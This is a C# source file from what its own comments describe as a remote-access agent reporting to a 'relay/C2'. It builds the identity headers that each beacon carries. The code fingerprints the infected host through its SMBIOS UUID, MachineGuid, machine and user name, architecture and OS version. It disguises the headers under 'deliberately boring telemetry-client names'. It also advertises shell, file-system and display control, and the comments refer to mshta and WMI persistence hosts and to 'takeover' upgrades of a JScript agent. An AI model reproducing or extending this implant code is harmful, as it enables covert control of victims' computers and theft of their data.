using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;

namespace CSharpAgent
{
    // Builds the identity header set (API 1 — X-Device-Id et al., deliberately boring
    // telemetry-client names) — the SAME contract every breed
    // ships, so an upgrade takeover keeps ONE stable agent row: the UUID follows the
    // canonical chain all breeds share (SMBIOS type-1 primary — docs/11 §4.3), and every
    // field is derived the same way. The differences from
    // the JScript agent are exactly two: X-Client-Id is 2 (this breed) and
    // X-Client-Features carries the FileSystem and UpgradeNative bits
    // (categories 0, 1, 2 and 4 -> 1700000000000000) where the JScript agent carries
    // only its upgrade arm.
    internal static class Identity
    {
        private const int SystemFirmwareTableInformation = 76;
        private const int STATUS_BUFFER_TOO_SMALL = unchecked((int)0xC0000023);
        internal const int CategoryShell = 0;
        internal const int CategoryFileSystem = 1;
        internal const int CategoryDisplay = 2;
        internal const int CategoryUpgradeNative = 4;
        private static void SetCapability(byte[] bits, int category)
        {
            bits[category / 8] |= (byte)(1u << (category % 8));
        }

        internal static string BuildCapabilityMask()
        {
            var bits = new byte[8];
            SetCapability(bits, CategoryShell);
            SetCapability(bits, CategoryFileSystem);
            SetCapability(bits, CategoryDisplay);
            SetCapability(bits, CategoryUpgradeNative);
            var hex = "";
            for (var i = 0; i < 8; i++)
                hex += bits[i].ToString("X2");
            return hex;
        }

        internal static readonly string Capabilities = BuildCapabilityMask();
        internal const int BreedId = 2;

        // A RANDOM per-RUNTIME key — NOT identity. A fresh value on every process launch
        // (one static initializer per AppDomain; Beacon.Run sends these headers on every
        // POST), shipped as X-Session-Id so the relay/C2 can tell agent RUNTIMES
        // apart on one machine: the machine uuid stays THE identity rows are keyed by, the
        // session key distinguishes concurrent or succeeding processes — after a 0x0B
        // UpgradeNetFramework takeover the beacons of the SAME machine uuid carry a NEW
        // key (ours), making the JS→C# handover visible. Identifies, authorizes nothing.
        private static readonly string SessionKey = Guid.NewGuid().ToString("D").ToLowerInvariant();

        internal static string[][] Build()
        {
            // CANONICAL machine uuid (docs/11 §4.3 — the chain every breed shares, so one
            // machine is one agent row regardless of breed): SMBIOS type-1 UUID first (the
            // exact string Win32_ComputerSystemProduct.UUID returns), then the 64-bit-view
            // MachineGuid, then omit (nullable — never a random GUID, never a placeholder;
            // the C2 reads a missing header as identity-less and fills its derived
            // fallback). SMBIOS first keeps the uuid stable across OS reinstalls and
            // distinct across hypervisor VM clones; MachineGuid is only the fallback
            // because firmware tables are absent on some hardware.
            var guid = SmbiosUuid();
            if (!LooksLikeGuid(guid)) guid = MachineGuid64View();
            if (!LooksLikeGuid(guid)) guid = "";

            var machineArch = MachineArch();
            var processArch = ProcessArch();
            var version = OsVersion();

            // REQUIRED headers carry compile-time constants. Every detection-derived field
            // is OPTIONAL: a value that could not be detected OMITS the header — never sent
            // as "" — so the relay/C2 see "not reported" instead of a fabricated default.
            // There is NO Bitness header: the process arch already carries the full width,
            // and x86_64/aarch64 are both 64-bit — a bare bit flag would say nothing about
            // which.
            var headers = new List<string[]>
            {
                new[] { "X-Api-Version", "1" },
                new[] { "X-Platform", "Windows" },
                new[] { "X-Client-Id", BreedId.ToString() },
                new[] { "X-Client-Features", Capabilities }
            };
            AddOptional(headers, "X-Device-Id", guid);
            AddOptional(headers, "X-Session-Id", SessionKey);
            AddOptional(headers, "X-Device-Name", Environment.MachineName);
            AddOptional(headers, "X-User-Id", Environment.UserName);
            AddOptional(headers, "X-Device-Arch", machineArch);
            AddOptional(headers, "X-App-Arch", processArch);
            AddOptional(headers, "X-OS-Version", version);
            AddOptional(headers, "X-OS-Build", BuildNumber(version));

            // SANITIZE BEFORE THE WIRE — CLR2's WebHeaderCollection.Add rejects any value
            // char whose LOW BYTE is a control char or DEL: b = c & 0xFF is fatal when
            // (b < 0x20 && b != tab) || b == 0x7F. Swept empirically across the whole BMP on
            // 2.0.50727 — this exact rule, zero mismatches: Cyrillic А-П (U+0410-U+041F,
            // low bytes 0x10-0x1F) THROW "value contains invalid control characters" while
            // а-я pass; U+200B throws; U+0080-U+009F pass. A localized box whose machine or
            // user name carries such letters died on POST #1 before a byte hit the network —
            // the Win7 hunt threw the SAME popup twice because the first sanitizer kept
            // Cyrillic. CLR4 only rejects real control chars, so this stricter rule is safe
            // on both sides. A value that needs ANY cleaning is garbage for the wire: the
            // OPTIONAL header is OMITTED entirely (never half-stripped — "not reported"
            // beats a mangled name). X-Device-Id/X-Session-Id are hex+dash and can never
            // bite; the fields that can (X-Device-Name, X-User-Id) are display metadata,
            // not identity — the row stays keyed by X-Device-Id. The JScript agent never
            // hits this: WinHttpRequest.SetRequestHeader validates nothing, so its Cyrillic
            // names ride fine and the row keeps showing them after a takeover.
            var omitted = new List<string>();
            for (var i = headers.Count - 1; i >= 0; i--)
            {
                if (WireSafe(headers[i][1])) continue;
                omitted.Add(headers[i][0]);
                headers.RemoveAt(i);
            }
#if DEBUG
            LastCleaningNote = omitted.Count == 0
                ? ""
                : "OMITTED — wire-unsafe chars: " + string.Join(", ", omitted.ToArray());
#endif
            return headers.ToArray();
        }

#if DEBUG
        /// <summary>What the last Build() had to omit, "" when nothing — diag-only (the
        /// omission itself runs in every config; only this report is compiled out).</summary>
        internal static string LastCleaningNote = "";
#endif

        /// <summary>True when every char survives CLR2's header-value check: its low byte
        /// must not be a control char (tab excepted) or DEL. Exact CLR2 rule — see the
        /// comment at the call site.</summary>
        public static bool WireSafe(string value)
        {
            for (var i = 0; i < value.Length; i++)
            {
                var b = value[i] & 0xFF;
                if ((b < 0x20 && b != 0x09) || b == 0x7F) return false;
            }
            return true;
        }

        public static bool WireSafe(char value)
        {
            var b = value & 0xFF;
            if ((b < 0x20 && b != 0x09) || b == 0x7F) return false;
            return true;
        }

        public static string WireValue(string value)
        {
            var cleaned = value.ToCharArray();
            for (var i = 0; i < cleaned.Length; i++)
            {
                var c = cleaned[i];
                cleaned[i] = c >= ' ' && c <= '~' ? c : '?';
            }
            return new string(cleaned);
        }
        /// <summary>Appends an OPTIONAL identity header only when its detection produced a
        /// value — omission is the wire form of "could not detect" (agents never send empty
        /// strings or placeholders).</summary>
        private static void AddOptional(List<string[]> headers, string name, string value)
        {
            if (!string.IsNullOrEmpty(value)) headers.Add(new[] { name, value });
        }

        private static bool LooksLikeGuid(string value)
        {
            if (value == null || value.Length != 36) return false;
            for (var i = 0; i < value.Length; i++)
            {
                var c = value[i];
                var dash = i == 8 || i == 13 || i == 18 || i == 23;
                if (dash) { if (c != '-') return false; }
                else if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f'))) return false;
            }
            return true;
        }

        /// <summary>MachineGuid read through the pinned 64-bit registry view — the view
        /// Windows setup wrote, regardless of which bitness hosts THIS assembly (x86 mshta
        /// takeover vs a 64-bit persistence/WMI host). The 32-bit view is deliberately
        /// never requested: Wow6432Node carries no MachineGuid on stock x64 Windows, so a
        /// 32-bit-view read silently fails and forks the fallback. On a 32-bit OS the
        /// flag is a no-op (single view). "" when unreadable.</summary>
        private static string MachineGuid64View()
        {
            try
            {
                const uint rrfRegSz = 0x02;
                const uint rrfSubkeyWow6464 = 0x00010000;
                var hkeyLocalMachine = new IntPtr(0x80000002L); // no sign extension on x64
                var data = new byte[128];
                var bytes = (uint)data.Length;
                uint type;
                AdvApi advApi;
                if (!AdvApi.TryCreateAdvApi(out advApi))
                    return "";
                if (advApi.RegGetValueW(hkeyLocalMachine,
                        @"SOFTWARE\Microsoft\Cryptography", "MachineGuid",
                        rrfRegSz | rrfSubkeyWow6464, out type, data, ref bytes) != 0)
                    return "";
                var value = System.Text.Encoding.Unicode.GetString(data, 0, (int)bytes);
                var nul = value.IndexOf('\0');
                if (nul >= 0) value = value.Substring(0, nul);
                return value.ToLowerInvariant();
            }
            catch { }
            return "";
        }

        public static uint QuerySystemFirmwareTable(uint provider, SYSTEM_FIRMWARE_TABLE_ACTION action, uint id,
                                                    byte[] buffer, uint size)
        {
            NtdllApi ntdll;
            if (!NtdllApi.TryCreateNtdll(out ntdll))
                return 0;
            if (buffer == null)
                size = 0; // size-probe form
            else if (size > (uint)buffer.Length)
                return 0;

            uint bufferSize = 16 + size;

            IntPtr info = IntPtr.Zero;

            try
            {
                info = Marshal.AllocHGlobal((int)bufferSize);

                Marshal.WriteInt32(info, 0, unchecked((int)provider));
                Marshal.WriteInt32(info, 4, (int)action);
                Marshal.WriteInt32(info, 8, unchecked((int)id));
                Marshal.WriteInt32(info, 12, unchecked((int)size));

                int status = ntdll.NtQuerySystemInformation(
                    SystemFirmwareTableInformation,
                    info,
                    bufferSize,
                    out bufferSize
                );

                if (status < 0 && status != STATUS_BUFFER_TOO_SMALL)
                    return 0;

                var tableLength = (uint)Marshal.ReadInt32(info, 12);

                if (status == STATUS_BUFFER_TOO_SMALL)
                    return tableLength;

                if (buffer == null || tableLength == 0 || tableLength > size)
                    return 0;

                Marshal.Copy(
                    new IntPtr(info.ToInt64() + 16),
                    buffer,
                    0,
                    (int)tableLength
                );

                return tableLength;
            }
            catch (OutOfMemoryException)
            {
                return 0;
            }
            finally
            {
                if (info != IntPtr.Zero)
                    Marshal.FreeHGlobal(info);
            }
        }
        /// <summary>SMBIOS type-1 System UUID via the raw 'RSMB' firmware table
        /// (QuerySystemFirmwareTable → NtQuerySystemInformation, no kernel32) — the
        /// CANONICAL machine uuid (docs/11 §4.3), byte-for-byte the string
        /// Win32_ComputerSystemProduct.UUID returns. No WMI dependency (the fetch-compile
        /// ships a single System reference). "" when the tables carry no usable type-1
        /// structure.</summary>
        private static string SmbiosUuid()
        {
            try
            {
                const uint rsmb = 0x52534D42;
                var size = QuerySystemFirmwareTable(rsmb, SYSTEM_FIRMWARE_TABLE_ACTION.SystemFirmwareTable_Get, 0, null, 0);
                if (size < 30) return ""; // 8-byte header + a minimal type-1 with the UUID
                var raw = new byte[size];
                if (QuerySystemFirmwareTable(rsmb, SYSTEM_FIRMWARE_TABLE_ACTION.SystemFirmwareTable_Get, 0, raw, (uint)raw.Length) != size) return "";
                return SmbiosUuidFromTable(raw);
            }
            catch { }
            return "";
        }

        /// <summary>The type-1 UUID out of a RAW_SMBIOS_DATA blob (the 8-byte head, then the
        /// structures), "" when no structure carries one. Pure: the tests feed it real
        /// tables.</summary>
        internal static string SmbiosUuidFromTable(byte[] raw)
        {
            var size = (uint)raw.Length;
            var length = (uint)(raw[4] | (raw[5] << 8) | (raw[6] << 16) | (raw[7] << 24));
            if (length > size - 8) length = size - 8;

            var pos = 0u;
            while (pos + 4 <= length)
            {
                var type = raw[8 + pos];
                var structLength = (uint)raw[8 + pos + 1];
                if (structLength < 4 || pos + structLength > length) return "";
                // Type 1 (System Information): the UUID sits at STRUCTURE offset 0x08
                // (spec offsets include the 4-byte type/length/handle header), so a
                // structure carrying the full 16 bytes must span at least 0x18 bytes.
                // Real tables are 0x1B/0x1C long; some omit trailing string-index fields.
                if (type == 1 && structLength >= 0x18)
                {
                    var offset = (int)(8 + pos + 8);
                    if (UuidPresent(raw, offset))
                        return FormatSmbiosUuid(raw, offset);
                    // all-0x00 ("not present") / all-0xFF ("not set") = the table has
                    // no uuid — keep walking (the PIA parser does the same).
                }
                // Skip the formatted area, then the double-NUL-terminated string set.
                pos += structLength;
                var nulRun = 0;
                while (pos < length)
                {
                    var b = raw[8 + pos];
                    pos++;
                    if (b == 0) { nulRun++; if (nulRun == 2) break; }
                    else nulRun = 0;
                }
            }
            return "";
        }

        /// <summary>False for the all-0x00 ("not present") and all-0xFF ("not set") SMBIOS
        /// uuids — both mean the firmware table carries no uuid and the chain must fall
        /// through instead of emitting a zero/FF guid.</summary>
        private static bool UuidPresent(byte[] raw, int offset)
        {
            var allZero = true;
            var allFF = true;
            for (var i = 0; i < 16; i++)
            {
                if (raw[offset + i] != 0x00) allZero = false;
                if (raw[offset + i] != 0xFF) allFF = false;
            }
            return !allZero && !allFF;
        }

        private static string FormatSmbiosUuid(byte[] raw, int offset)
        {
            var uuid = new byte[16];
            Array.Copy(raw, offset, uuid, 0, 16);
            // The firmware keeps the first three fields little-endian and Windows prints them
            // swapped (Win32_ComputerSystemProduct.UUID) whatever the table's version - a 2.3
            // Hyper-V table renders the same way. So the swap is never version-gated.
            Array.Reverse(uuid, 0, 4);
            Array.Reverse(uuid, 4, 2);
            Array.Reverse(uuid, 6, 2);
            var hex = "0123456789abcdef";
            var chars = new char[36];
            var ci = 0;
            for (var i = 0; i < 16; i++)
            {
                if (i == 4 || i == 6 || i == 8 || i == 10) chars[ci++] = '-';
                chars[ci++] = hex[uuid[i] >> 4];
                chars[ci++] = hex[uuid[i] & 0x0F];
            }
            return new string(chars);
        }

        // Machine arch via NtQuerySystemInformation — WOW64-proof (the JScript agent takes the WMI
        // CPU Architecture code; the native call is its equivalent). Same output vocabulary:
        // 9 → x86_64, 0 → i386, 12 → aarch64.
        private static string MachineArch()
        {
            string archResult = "";
            try
            {
                NtdllApi ntdll;
                if (NtdllApi.TryCreateNtdll(out ntdll))
                {
                    // SystemProcessorInformation requires a 12-byte buffer
                    int structSize = 12; 
                    IntPtr buffer = Marshal.AllocHGlobal(structSize);

                    try
                    {
                        uint returnLength;
                        int status = ntdll.NtQuerySystemInformation(1, buffer, (uint)structSize, out returnLength);
                        if (status == 0)
                        {
                            // Read the first ushort (wProcessorArchitecture) directly from the buffer offset 0
                            ushort arch = (ushort)Marshal.ReadInt16(buffer);
                            if (arch == 9) archResult = "x86_64";
                            else if (arch == 0) archResult = "i386";
                            else if (arch == 12) archResult = "aarch64";
                        }
                    }
                    finally
                    {
                        Marshal.FreeHGlobal(buffer);
                    }
                }
            }
            catch
            {
            }

            if (string.IsNullOrEmpty(archResult))
            {
                var env = Environment.GetEnvironmentVariable("PROCESSOR_ARCHITEW6432");
                if (string.IsNullOrEmpty(env)) env = Environment.GetEnvironmentVariable("PROCESSOR_ARCHITECTURE");
                archResult = MapArchName(env);
            }

            return archResult;
        }

        // Process arch from PROCESSOR_ARCHITECTURE (the arch of the process we run IN — the
        // x86 mshta host under EnsureX86Host reports x86). Unmapped values contribute "".
        private static string ProcessArch()
        {
            return MapArchName(Environment.GetEnvironmentVariable("PROCESSOR_ARCHITECTURE"));
        }

        private static string MapArchName(string value)
        {
            if (value == "AMD64") return "x86_64";
            if (value == "x86") return "i386";
            if (value == "ARM64") return "aarch64";
            return "";
        }

        // OS version via RtlGetVersion — the truthful source. Format: "major.minor.build" — X-OS-Build is its tail.
        // Falls back to empty string on failure instead of Environment.OSVersion to prevent compatibility lies on Win 8.1+
        private static string OsVersion()
        {
            try
            {
                var info = new OSVERSIONINFOW();
                info.dwOSVersionInfoSize = Marshal.SizeOf(typeof(OSVERSIONINFOW));
                NtdllApi ntdll;
                if (NtdllApi.TryCreateNtdll(out ntdll))
                {
                    if (ntdll.RtlGetVersion(ref info) == 0)
                    {
                        return info.dwMajorVersion + "." + info.dwMinorVersion + "." + info.dwBuildNumber;
                    }
                }
            }
            catch { }

            return "";
        }

        private static string BuildNumber(string osVersion)
        {
            if (osVersion == null) return "";
            var lastDot = osVersion.LastIndexOf('.');
            return lastDot < 0 ? osVersion : osVersion.Substring(lastDot + 1);
        }
    }
}